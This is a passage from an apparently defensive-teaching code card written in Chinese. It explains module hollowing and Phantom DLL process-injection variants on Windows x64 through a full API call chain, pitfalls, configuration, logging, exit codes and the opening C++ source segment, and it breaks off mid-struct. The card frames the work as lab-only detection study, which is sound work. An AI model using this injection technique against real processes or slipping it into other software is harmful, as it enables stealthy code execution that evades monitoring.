# 模块镂空与 Phantom DLL（R-C2X-155）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（注入端与目标同为 x64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`psapi.lib`、`bcrypt.lib`、MSVC 19.3x（VS 2022 17.x x64 工具集） ｜ 前提与权限：仅已授权隔离靶场或自建测试虚拟机内的非关键自建测试进程；目标句柄需 `PROCESS_VM_WRITE`、`PROCESS_VM_OPERATION`、`PROCESS_VM_READ`、`PROCESS_QUERY_INFORMATION`、`PROCESS_QUERY_LIMITED_INFORMATION`、`PROCESS_CREATE_THREAD`（检查模式仅查询与读）；同架构 x64；自备 `<DECOY_DLL>` 含导出函数；写模式须显式 `--lab-owned` ｜ 动作：变体 A `CreateRemoteThread(LoadLibraryW(<DECOY_DLL>))` → `EnumProcessModules`+`GetModuleInformation` 取模块基址 → `VirtualProtectEx(.text, PAGE_EXECUTE_READWRITE)` → `WriteProcessMemory` 覆写导出函数/入口代码 → `VirtualProtectEx(PAGE_EXECUTE_READ)` → `FlushInstructionCache` → `CreateRemoteThread` 调导出；变体 B `CreateFileW(<DECOY_DLL>)` → `NtCreateSection(SEC_IMAGE, PAGE_READONLY)` → `NtMapViewOfSection` 到目标（不执行 `DllMain`、不走 `LoadLibrary`）→ 覆写映像入口节 → `NtCreateThreadEx` 入口 → 可选 `NtUnmapViewOfSection`；两变体均做磁盘 `.text` 与目标内存页 SHA-256 对照及 `NtQueryVirtualMemory(MemoryMappedFilenameInformation)` 来源核对 ｜ 占位符：`<TARGET_PID>`、`<DECOY_DLL>`、`<SHELLCODE_FILE>`、`<PAYLOAD_PE>`、`<CONFIG_FILE>`、`<LOG_LEVEL>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-155 的完整可编译 C++17 单文件实现，源文件保存为 `模块镂空与PhantomDLL.cpp`（UTF-8 无 BOM）。程序面向防守方与学习者，在隔离靶场自建测试进程上演示两种“把合法 DLL 映像当可写代码容器”的注入变体：**变体 A（模块镂空）**先让目标用 `LoadLibraryW` 正常加载诱饵 DLL（可在 PEB 模块链表与 Sysmon 7 中看到合法加载），再把其 `.text` 保护改为 `PAGE_EXECUTE_READWRITE`，把导出函数起始字节覆写为自备无害测试载荷，恢复 `PAGE_EXECUTE_READ` 并 `FlushInstructionCache`，最后在目标内调用该导出；**变体 B（Phantom DLL hollowing）**用 `NtCreateSection(SEC_IMAGE, PAGE_READONLY, hFile)` 加 `NtMapViewOfSection` 把同一诱饵 DLL 作为映像节直接映射进目标，不执行 `DllMain`、不进 PEB 模块链表，再覆写入口点节并通过 `NtCreateThreadEx` 从入口执行。用途是让防守者对照观察「合法模块加载后的代码页改写」「无加载记录的映像映射」「磁盘与内存 `.text` 哈希不一致」三类信号在 Sysmon、ETW-TI、内存扫描与 pe-sieve 类对照工具中的表现。

程序提供三种互不混用的运行模式：

- **`--selftest`（离线自检）**：只做 SHA-256 已知向量、合成 x64 PE 的解析与 RVA 换算、严格 JSON 解析（字段提取、重复键、类型与数值分支）、UTF-8 与 uint64 解析断言；**不打开目标进程、不调用 `OpenProcess`、不创建节或线程**。
- **`--inspect-only`（只读检查）**：用只含查询与读权限的句柄检查诱饵 DLL 是否已加载、输出其基址与 `SizeOfImage`、查询 `MemoryMappedFilenameInformation` 来源路径并做磁盘/内存 `.text` SHA-256 对照；不申请 `PROCESS_VM_WRITE`/`PROCESS_VM_OPERATION`，不改保护、不写内存。
- **写模式（`--mode module|phantom`，须显式 `--lab-owned`）**：先读并校验磁盘 `<DECOY_DLL>`，加载 `<SHELLCODE_FILE>`（`--payload shellcode`）或 `<PAYLOAD_PE>` 入口节片段（`--payload pe`，不处理重定位/导入，只作演示字节），再打开目标执行对应变体。`--restore` 要求线程在等待窗口内结束后把原字节与保护写回（变体 A 另以远线程调用 `FreeLibraryW` 收回引用计数）；`--unmap` 仅用于变体 B，在线程结束后调用 `NtUnmapViewOfSection` 解除映射。线程超时未结束时保留改动并记 `restore.skipped`/`unmap.skipped`，不强行改写正在执行的代码页。

安全边界：所有示例只用本机占位符与隔离靶场路径，不写真实域名、公网 IP、令牌、凭据或密钥。`<DECOY_DLL>` 只用自备 DLL 或系统合法 DLL，测试前确认 DLL 位数与目标一致；`<SHELLCODE_FILE>`/`<PAYLOAD_PE>` 只放操作者自备的无害测试桩（例如 1 字节 `C3` 的 `ret`，或返回常数的小函数字节）。目标进程必须是操作者在测试虚拟机内启动的非系统、非关键、非 PPL 自建测试进程；程序内置 PID 0/4/自身 PID 拒绝、`IsProcessCritical` 与关键系统映像名拒绝、WOW64 目标拒绝与显式 `--lab-owned` 确认。不绕过 CIG/ACG/CFG 或 EDR，不做持久化、不访问网络；测试后结束靶进程或恢复快照。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与详尽注释按 [写作规范](../../../../项目文档/写作规范.md)。与同目录 [特殊用户 APC 注入](特殊用户APC注入.md)、[线程执行劫持](线程执行劫持.md) 的区别：本卡不分配私有可执行页，而是改写已加载或已映射的 `MEM_IMAGE` 代码页；与 [Section 映射注入](../../../检测响应/免杀与终端规避/代码卡/注入/Section映射注入.md) 的区别：Section 映射注入通常用匿名节承载私有载荷，本卡以磁盘诱饵 DLL 的 `SEC_IMAGE` 映像为容器并保留其文件来源，因此内存—磁盘对照是核心检测面。

证据状态：**文档核对**。源码与检测说明按微软官方 API 文档、库内 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 D02 约定静态撰写；**未在靶场编译、未运行、未采集实机 Sysmon/ETW 事件**，CIG/ACG/CET 与各 Windows 版本上的具体拒绝码、`NtMapViewOfSection` 信息类状态需在隔离虚拟机复测确认。

### 调用链关键约定与易错点

1. **变体 A 的基址来源不能用远线程退出码**。`CreateRemoteThread(LoadLibraryW, remotePath)` 的线程退出码是 `DWORD`，而 x64 `HMODULE` 为 64 位，`GetExitCodeThread` 只能拿到低 32 位，不能直接当基址；本卡只用非 0 退出码判断加载动作成功，随后以 `EnumProcessModules` + `GetModuleFileNameExW` 按规范化全路径匹配 `<DECOY_DLL>`，再用 `GetModuleInformation` 取真实基址与 `SizeOfImage`；取到后还会 `ReadProcessMemory` 读取目标内 DOS/NT 头，确认 `SizeOfImage` 与磁盘 PE 一致。清单行列出的“目标内 `GetModuleHandleW`”同样可行，但需要一个远程调用桩把 64 位返回值写回可读缓冲；外部枚举法代码更短且不需要额外桩。
2. **`LoadLibraryW` 的引用计数与模块预先加载**。若目标在注入前已加载同一 DLL，`LoadLibraryW` 只增加引用计数并返回同一基址；`--restore` 收尾的 `FreeLibraryW` 只减本卡增加的那一次引用，不会卸载原有模块，字节与保护由 `restorePatchBytes` 写回磁盘原文。`VirtualProtectEx` 改的是目标进程内的映像页（写时复制），磁盘文件 `<DECOY_DLL>` 从不被修改；因此检测面是“内存页与磁盘文件不一致”，而非文件被改写。
3. **`VirtualProtectEx` 对映像页失败面**。`MEM_IMAGE` 代码页的原始保护通常是 `PAGE_EXECUTE_READ`（查询时可能显示 `PAGE_EXECUTE_WRITECOPY` 语义）；`VirtualProtectEx(..., PAGE_EXECUTE_READWRITE, &old)` 会触发写时复制并允许写入，但在开启 ACG（`ProcessDynamicCodePolicy`）、部分 CIG 策略或 EDR 页保护回调拦截时可能返回 `ERROR_ACCESS_DENIED`（5）或 `ERROR_NOACCESS`（998），本程序归退出码 4 `E_PERM`；返回 `ERROR_INVALID_PARAMETER`（87）则归退出码 3 `E_VERIFY`。若目标 DLL 位于只读共享且写时复制被策略禁止，或页已被保护为不可写且回调拒绝，写入前即失败并恢复原保护，不留下 `PAGE_EXECUTE_READWRITE` 窗口。`PAGE_EXECUTE_READWRITE` 窗口只在 `VirtualProtectEx(RWX)` 到 `VirtualProtectEx(PAGE_EXECUTE_READ)` 之间存在，恢复后页为 RX。
4. **覆写落点、导出解析与 `.text` 边界**。变体 A 默认覆写导出函数 `LabEntry`（可用 `--export` 改），导出 RVA 从磁盘 PE 导出表（`IMAGE_DIRECTORY_ENTRY_EXPORT`：`AddressOfFunctions`、`AddressOfNames`、`AddressOfNameOrdinals`）解析，不支持转发导出；变体 B 覆写 `AddressOfEntryPoint`。两变体都要求落点位于 `.text` 且从落点起能容纳全部载荷，否则在改保护前退出 3 `E_VERIFY`。保护范围按 `.text` 所在页区间整段设置；`FlushInstructionCache` 针对落点长度调用，目标 `CreateRemoteThread`/`NtCreateThreadEx` 的起始地址即“映像基址 + 落点 RVA”。
5. **变体 B 的 `SEC_IMAGE` 语义与非 0 成功状态**。`NtCreateSection(&hSec, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile)` 从磁盘 DLL 文件创建映像节，`NtMapViewOfSection(hSec, hTarget, &base, 0, 0, nullptr, &viewSize, ViewShare(1), 0, PAGE_READONLY)` 把整幅映像按节布局映射进目标地址空间：不调用 `DllMain`、不解析导入/重定位（DLL 自身导入由节映射保留的 IAT 布局决定，覆写载荷必须位置无关）、不插入 PEB 模块链表、不产生 `LdrLoadDll` 调用。`NtMapViewOfSection` 在首选基址被占用时会返回信息类状态 `STATUS_IMAGE_NOT_AT_BASE`（`0x40000003`，`>= 0` 仍为成功），本卡用 `ntSuccess(st)` 判断 `st >= 0`，不能写成 `st == 0`。映射成功后节句柄即可关闭，视图由目标进程内的映射引用持有；默认保留视图供线程执行，`--unmap` 且线程已结束时才 `NtUnmapViewOfSection`。
6. **Phantom 视图的覆写与 Unmap 时序**。映像节映射出来的初始页为 RX，覆写仍要经过 `VirtualProtectEx(RWX)` → `WriteProcessMemory` → `VirtualProtectEx(PAGE_EXECUTE_READ)` → `FlushInstructionCache`，步骤与变体 A 完全一致（共用 `applyPatch`）；不能在 RX 页上直接写，也不应把整个视图设成 RWX 后不恢复。**不能在线程仍运行时 `NtUnmapViewOfSection`**（线程 RIP 落在被解除的页上会触发访问违例）；程序只在等待线程 `WAIT_OBJECT_0` 后执行 `--unmap`，超时则保留视图并记 `unmap.skipped`。失败路径的回滚顺序为“恢复原字节与保护 → 远线程 `FreeLibraryW`（仅变体 A 已加载时）→ `NtUnmapViewOfSection`（仅变体 B 已映射时）”。
7. **校验对照：磁盘 `.text` 与目标内存页、映射来源**。`verifyTextAndPath` 每次从磁盘 `<DECOY_DLL>` 的 `.text` 原始数据与目标“基址 + `.text` RVA”各读 `min(VirtualSize, SizeOfRawData)` 字节，分别算 SHA-256；覆写前应看到 `equal=1`，覆写后应看到 `equal=0`（日志只显示摘要前 8 位十六进制）。同时调用 `NtQueryVirtualMemory(hProc, base, MemoryMappedFilenameInformation(2), ...)` 取该视图的 `UNICODE_STRING` 来源路径（通常为 `\Device\HarddiskVolumeN\...\decoy.dll` 设备路径），先校验返回的 `Buffer` 指针落在本地缓冲内再转 UTF-8 记录。变体 A 的模块来源是已加载模块的映像视图，变体 B 的节映射视图同样带文件来源；`MEM_PRIVATE` 匿名页上该信息类通常返回页文件映射或失败，不能把“查询失败”当作“无映像”，需结合 `VirtualQueryEx` 的 `Type`/`MappedFilename` 判断。
8. **载荷模式与 PE 内容的边界**。`--payload shellcode` 读取 `<SHELLCODE_FILE>` 原始字节（1 B–16 MiB），拒绝以 `MZ` 开头的文件并提示改用 `--payload pe`，要求载荷位置无关、以 `ret` 或线程退出结束；`--payload pe` 读取 `<PAYLOAD_PE>`（≤64 MiB）并校验 x64 PE，然后从 `AddressOfEntryPoint` 对应文件偏移起截取“入口点所在节剩余原始数据，最多 64 KiB”作为演示字节写入目标，**不做重定位、不重建导入、不处理 TLS/CFG**，仅用于演示“PE 内容被覆写进映像页后磁盘/内存 `.text` 哈希不一致”，不应期待任意 PE 可直接执行。`--export` 仅对变体 A 生效，导出名限定 1–128 字符的 `[A-Za-z0-9_@?$.-]`。
9. **等待窗口、线程退出与目标卸载竞态**。`--wait-ms` 默认 1500、范围 0–60000，只影响收尾等待与日志判定，不影响线程继续运行：超时后关闭本进程持有的线程句柄，线程仍在目标内继续执行；若目标随后退出或卸载模块/解除映射，后续 `ReadProcessMemory`/`WriteProcessMemory` 会返回 `ERROR_PARTIAL_COPY`（299，归 `E_VERIFY`）或 `ERROR_INVALID_PARAMETER`（87），回滚会记 `rollback.done` 对应位为 0 并提示销毁靶进程或恢复快照。检查模式若目标已卸载诱饵 DLL，`findRemoteModule` 返回 false 并输出 `inspect.ok ... not loaded`，退出 0；写模式则 `module.not_found` 归 `E_VERIFY`（3）。
10. **四层配置与显式 PID 约束**。`<TARGET_PID>` 有 D02 默认 `1234`，但它是示意值：除 `--selftest` 外，程序要求该值在命令行、`CSKF_TARGET_PID` 或 JSON 中显式出现，否则退出 1 `E_ARG`；PID 0/4/自身 PID 拒绝。`<DECOY_DLL>` 在 D02 第 2 节无现成项，本卡按需求行与 D02 第 2.1 节命名规则声明为卡级占位符（默认 `C:\lab\app\decoy.dll`；跨卡复用前须登记 D02 第 2 节并同步 D18 术语表），必须以 `.dll` 结尾且长度 ≤260。`--mode module|phantom`、`--payload shellcode|pe`、`--export`、`--wait-ms`、`--restore`、`--unmap` 是本卡自有命令行选项，不扩展 D02 占位符表。

## 配置、占位符与日志

占位符只用本卡需要的 D02 项与卡内声明的 `<DECOY_DLL>`；其余程序选项在命令行说明，不写入 JSON 字段：

| 占位符 | 类型与默认值（D02/卡内） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，D02 默认 `1234`（示意值）；正整数，避开 0/4/自身 PID，除自检外须显式提供 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT`（数字宏） | `--pid` | 自建靶测试进程 PID；写模式与检查模式均使用 |
| `<DECOY_DLL>`（本卡声明） | path，默认 `C:\lab\app\decoy.dll`；1–260 字符、以 `.dll` 结尾，x64 PE 且含导出函数；自备或系统合法 DLL | `decoy_dll` | `CSKF_DECOY_DLL` | `CSKF_DECOY_DLL_DEFAULT` | `--decoy` | 被 `LoadLibraryW` 加载或被 `NtCreateSection(SEC_IMAGE)` 映射的诱饵映像，也是磁盘 `.text` 对照来源 |
| `<SHELLCODE_FILE>` | path，D02 默认 `./payload/shellcode.bin`；1 B–16 MiB，不提交二进制 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | `--payload shellcode`（默认）时的原始无害测试桩字节 |
| `<PAYLOAD_PE>` | path，D02 默认 `./payload/demo.exe`；≤64 MiB，PE32+ x64，不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload-pe` | `--payload pe` 时取入口所在节起始片段的来源 |
| `<CONFIG_FILE>` | path，D02 默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB、UTF-8 无 BOM、顶层对象、拒绝重复键 |
| `<LOG_LEVEL>` | enum，D02 默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤阈值，低于该级别不输出 |

本卡自有选项（不是 D02 占位符）：`--selftest`（离线自检）、`--inspect-only`（只读检查，不写目标）、`--lab-owned`（写模式必需的显式确认）、`--mode module|phantom`（默认 `module`）、`--payload shellcode|pe`（默认 `shellcode`）、`--export <name>`（默认 `LabEntry`，仅变体 A）、`--wait-ms <ms>`（0–60000，默认 1500）、`--restore`（线程结束后写回原字节并恢复保护；变体 A 另 `FreeLibraryW`）、`--unmap`（仅变体 B，线程结束后解除映射）、`--help`。`--selftest` 与 `--inspect-only` 互斥；`--restore`/`--unmap` 不得与 `--inspect-only` 同用；`--unmap` 只能与 `--mode phantom` 同用，违反均退出 1 `E_ARG`。

四层合并顺序为 `命令行 > CSKF_* 环境变量 > JSON 配置字段 > 编译期默认宏`。错误分类：未知参数、缺值/空值、数值格式或范围非法、`log_level` 非枚举、非自检未显式提供 PID、PID 0/4/自身、写模式缺 `--lab-owned`、路径格式不符、显式 `--config` 不存在、JSON 数值越界/负数/小数退出 1（`E_ARG`）；JSON 语法错误、UTF-8 BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象、尾随内容退出 3（`E_JSON`）；JSON 字段类型不符、环境变量数字解析失败退出 3（`E_VERIFY`）；配置读取被拒退出 4（`E_PERM`）；默认配置缺失跳过文件层并记 `config.default_missing` WARN；未知 JSON 字段只记字段名 WARN。

隔离靶场 `cskf.json` 示例（只含本卡字段，合法 JSON，可用 `jq -e . cskf.json >/dev/null` 校验；不含真实令牌、凭据与主机信息）：

```json
{
  "target_pid": 1234,
  "decoy_dll": "C:\\lab\\app\\decoy.dll",
  "shellcode_file": "./payload/shellcode.bin",
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```

条件：仅在已授权隔离靶场临时目录使用；运行前把 `1234` 换为自建靶进程真实 PID（`Get-Process -Id <PID>` 确认），`decoy_dll` 指向自备同架构 DLL 的绝对或相对路径（长度 ≤260，中文路径建议由 JSON 以 UTF-8 提供），`shellcode_file`/`payload_pe` 指向自备无害测试文件；测试后删除，不提交入库。JSON 不支持注释与尾随逗号。

检测/噪声：读取配置文件只产生操作端普通文件读（Sysmon 11 不覆盖纯读），不接触目标；`config.loaded` 只记 PID、模式、载荷类型、导出名、日志级别与是否加载 JSON，不打印配置原文、路径内容或载荷字节；未知字段只记字段名。

`stderr` 日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `modhollow`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字节）；可选 `err`、`bytes`、`duration_ms`。事件名：`config.default_missing`、`config.unknown_field`、`config.loaded`、`selftest.begin`、`selftest.ok`、`fatal`、`decoy.parsed`、`payload.loaded`、`target.checked`、`inspect.ok`、`module.load_request`、`module.loaded`、`module.not_found`、`module.unloaded`、`module.unload_failed`、`verify.path`、`verify.text`、`phantom.section`、`phantom.mapped`、`phantom.unmapped`、`phantom.unmap_failed`、`protect.rwx`、`write.ok`、`protect.restore`、`flush.ok`、`thread.started`、`thread.finished`、`thread.timeout`、`thread.wait_failed`、`restore.bytes`、`restore.skipped`、`unmap.skipped`、`action.ok`、`rollback.done`、`rollback.error`。以下日志示例为虚构示意值（时间戳、PID、基址与摘要均非实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"modhollow","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 mode=module payload=shellcode export=LabEntry log_level=INFO json_loaded=1"}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"modhollow","event":"decoy.parsed","session_id":"","task_id":"","rc":0,"msg":"decoy dll parsed: text_rva=0x1000 text_size=0x200 entry=0x1000"}
{"ts":"2026-12-23T08:00:00.120Z","level":"INFO","component":"modhollow","event":"module.load_request","session_id":"","task_id":"","rc":0,"msg":"LoadLibraryW remote thread requested for decoy dll","bytes":44}
{"ts":"2026-12-23T08:00:00.180Z","level":"INFO","component":"modhollow","event":"protect.rwx","session_id":"","task_id":"","rc":0,"msg":"image .text protection set PAGE_EXECUTE_READWRITE: bytes=4096 old=0x20"}
{"ts":"2026-12-23T08:00:00.190Z","level":"INFO","component":"modhollow","event":"verify.text","session_id":"","task_id":"","rc":0,"msg":"text sha256 (after): disk=1a2b3c4d mem=9e8f7a6b equal=0","bytes":512}
{"ts":"2026-12-23T08:00:00.200Z","level":"INFO","component":"modhollow","event":"thread.started","session_id":"","task_id":"","rc":0,"msg":"remote thread started at patched module export"}
{"ts":"2026-12-23T08:00:00.260Z","level":"INFO","component":"modhollow","event":"thread.finished","session_id":"","task_id":"","rc":0,"msg":"remote thread finished: exit_code=0"}
{"ts":"2026-12-23T08:00:00.261Z","level":"INFO","component":"modhollow","event":"action.ok","session_id":"","task_id":"","rc":0,"msg":"module hollowing finished: thread_finished=1 restored=0","duration_ms":141}
```

条件：仅在已授权隔离靶场运行；`stderr` 重定向到仅当前用户可读写的临时文件（如 `.\模块镂空与PhantomDLL.exe --selftest 2> verify.jsonl`），用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c . verify.jsonl` 校验；变体 B 成功顺序为 `phantom.section` → `phantom.mapped` → `protect.rwx` → `write.ok` → `protect.restore` → `flush.ok` → `thread.started` → `thread.finished` → `action.ok`。

检测/噪声：这些 JSONL 是本程序自产审计日志，不是 Windows/Sysmon/ETW 系统遥测，不能替代检测数据源；`msg` 只含阶段、PID、路径基名、RVA/长度、摘要前 8 位与结果位，不写载荷字节、完整路径正文或凭据。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 全部断言通过；`--inspect-only` 完成检查；写模式变体 A/B 完成覆写并在等待窗口内成功启动入口线程（含超时后保留改动的成功路径） |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；数值非法/越界；非自检未显式提供 `target_pid`；PID 0/4/自身；写模式缺 `--lab-owned`；模式/载荷枚举非法；路径格式不符；`--unmap` 未配 `--mode phantom`；`--selftest` 与 `--inspect-only` 同用；显式 `--config` 不存在（`E_ARG`）；目标 PID 不存在或诱饵 DLL/载荷文件不存在（`E_NOT_FOUND`）；JSON `target_pid` 为负数/小数/溢出（`E_ARG`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | 配置或文件非权限类 I/O 失败；`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`FlushInstructionCache` 非权限非参数类失败；`NtCreateSection`/`NtMapViewOfSection`/`NtCreateThreadEx` 其他 NTSTATUS；`LoadLibraryW` 远线程等待超时（`E_TIMEOUT`）；`main` 兜底未预期异常 |
| 3 | `E_JSON` / `E_VERIFY` | 配置 JSON 语法错误、BOM、非 UTF-8、空文件、超 1 MiB、重复键、顶层非对象、尾随内容（`E_JSON`）；非 x64 构建或页大小非 4096；诱饵 DLL 或载荷 PE 非 x64/畸形；导出函数未找到或为转发导出；覆写范围超出 `.text`；目标内模块头与磁盘映像不符；目标为 WOW64；`VirtualProtectEx` 返回 `ERROR_INVALID_PARAMETER`、短读/短写、`ERROR_PARTIAL_COPY`；自检断言失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取被拒；`OpenProcess`/`VirtualProtectEx`/`WriteProcessMemory` 返回 `ERROR_ACCESS_DENIED` 或 `ERROR_NOACCESS`（含 CIG/ACG/EDR 页保护拦截的预期失败面，未实机验证）；`LoadLibraryW` 远线程创建被拒或 `NtCreateSection`/`NtMapViewOfSection`/`NtCreateThreadEx` 返回 `STATUS_ACCESS_DENIED`（`E_PERM`）；本卡未使用 `E_AUTH` |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS 模块镂空与PhantomDLL.cpp kernel32.lib psapi.lib bcrypt.lib`（MSVC 19.3x 及以上，VS 2022 17.x x64 本机工具命令提示符；Windows SDK 10.0.22621；输出 `模块镂空与PhantomDLL.exe`，编译产物 `.exe`/`.obj` 不提交；源文件与程序名为 UTF-8 中文路径时确保终端代码页支持）。

校验：`模块镂空与PhantomDLL.exe --selftest`（离线核对 SHA-256、合成 PE 解析与 RVA 换算、严格 JSON 字段/重复键/类型/数值分支、UTF-8 与 uint64 解析；期望 `stdout` 输出 `selftest ok: sha256=1 pe_parse=1 rva_map=1 json_parse=1 json_dup_reject=1 json_type=1 json_value=1 utf8=1 u64=1 no_target_touch=1`、退出码 0，`stderr` 为 D02 JSON Lines，可用 `2> verify.jsonl` 后 `jq -c . verify.jsonl` 校验；JSON 示例另用 `jq -e . cskf.json >/dev/null` 校验；本卡未编译、未运行）。

## 代码单元

源码按职责分为 17 段，下方每段依次给出 1–2 句解析、一个代码块与紧邻的 `条件：`、`检测/噪声：` 两行；各段按源码顺序排列，段边界落在函数或完整类型定义边界，按序拼合（去掉各块首行 `// 模块镂空与PhantomDLL.cpp 第 n/17 段` 注释）即得可由 `构建：` 命令直接编译的 `模块镂空与PhantomDLL.cpp`。第 1–5 段为类型、日志、编码校验、JSON 与摘要/文件读取基础；第 6–7 段为 PE 解析、导出查找与载荷装载；第 8–11 段为目标预检、模块/节操作、校验与覆写原语；第 12–13 段为变体 A/B 主流程；第 14–17 段为参数、四层配置、回滚守卫、自检与入口编排。注释按 [写作规范](../../../../项目文档/写作规范.md)「详尽注释」与 D02 第 7.1 节补写，写意图、约束与失败走向。

### 1. 编译前提、宏默认值、常量、类型与全局回滚状态

本段给出编译开关、头文件与链接库、6 个编译期默认宏、配置与载荷上限、目标访问掩码、ntdll 导出函数指针类型、`CardError`、`Options`/`Config`/`Payload`/`PeInfo` 与全局回滚状态。全局句柄与备份只在本进程地址空间内保存目标侧资源引用与原始字节，供异常路径恢复。

```cpp
// 模块镂空与PhantomDLL.cpp 第 1/17 段：文件头、宏默认值、常量、类型与全局状态
// 模块镂空与 Phantom DLL 注入 —— R-C2X-155 防守教学实现（仅隔离靶场自建的测试进程）。
// 变体 A：远线程 LoadLibraryW 加载诱饵 DLL 后覆写其映像代码页；变体 B：SEC_IMAGE 节映射到目标后覆写入口。
// 输出：stderr JSON Lines 日志（D02 第 4 节）、stdout 自检/帮助摘要、退出码 0–4（D02 第 5.1 节）。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // Windows 10 基线：声明 IsProcessCritical、QueryFullProcessImageNameW 等接口
#endif
#include <windows.h>
#include <psapi.h>   // EnumProcessModules、GetModuleInformation、GetModuleFileNameExW
#include <bcrypt.h>  // BCrypt CNG：SHA-256 磁盘/内存 .text 摘要
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwctype>
#include <exception>
#include <string>
#include <vector>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "bcrypt.lib")
// 六个编译期默认宏仅对应隔离靶场占位符示意值；不得写入真实地址、凭据或密钥。
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_DECOY_DLL_DEFAULT
#define CSKF_DECOY_DLL_DEFAULT "C:\\lab\\app\\decoy.dll"
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
namespace {
// 配置与载荷上限：1 MiB JSON、16 MiB 原始载荷、64 MiB 的 DLL/PE、4 KiB 页、60 秒最大等待窗口、PE 演示片段 64 KiB。
constexpr DWORD kMaxCfgBytes = 1048576, kMaxShellcodeBytes = 16777216, kMaxDllBytes = 67108864, kMaxPeBytes = 67108864;
constexpr DWORD kPageSize = 4096, kMaxWaitMs = 60000, kMaxPePayloadBytes = 65536;
// 写模式权限掩码：跨进程读写/改写保护、查询路径、创建远线程；检查模式只申请查询与读，不包含任何写位。
constexpr DWORD kAccessAction = PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
                                PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_CREATE_THREAD;
constexpr DWORD kAccessInspect = PROCESS_QUERY_INFORMATION | PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ;
// MemoryMappedFilenameInformation 的稳定信息类值；未直接包含 winternl.h 时以常量 2 调用 NtQueryVirtualMemory。
constexpr ULONG kMemoryMappedFilenameInformation = 2;
// ntdll 原生接口函数指针类型：只声明参数类型，OBJECT_ATTRIBUTES 等指针参数传 nullptr。
using PFN_NtCreateSection = LONG (NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
using PFN_NtMapViewOfSection = LONG (NTAPI*)(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, ULONG, ULONG, ULONG);
using PFN_NtUnmapViewOfSection = LONG (NTAPI*)(HANDLE, PVOID);
using PFN_NtCreateThreadEx = LONG (NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
using PFN_NtQueryVirtualMemory = LONG (NTAPI*)(HANDLE, PVOID, ULONG, PVOID, SIZE_T, PSIZE_T);
// 受控错误：code 为 D02 退出码 0–4，shortCode 为 E_* 短码，detail 写入 fatal 日志的 err 字段。
struct CardError : std::exception {
    int code; const char* shortCode; std::string detail;
    CardError(int c, const char* sc, std::string d) : code(c), shortCode(sc), detail(std::move(d)) {}
};
// CLI 选项：保留“谁显式提供”的来源标记，供四层配置合并判断覆盖优先级与 PID 是否显式给出。
struct Options {
    std::string configPath, logLevel, decoyDll, shellcodeFile, payloadPe;
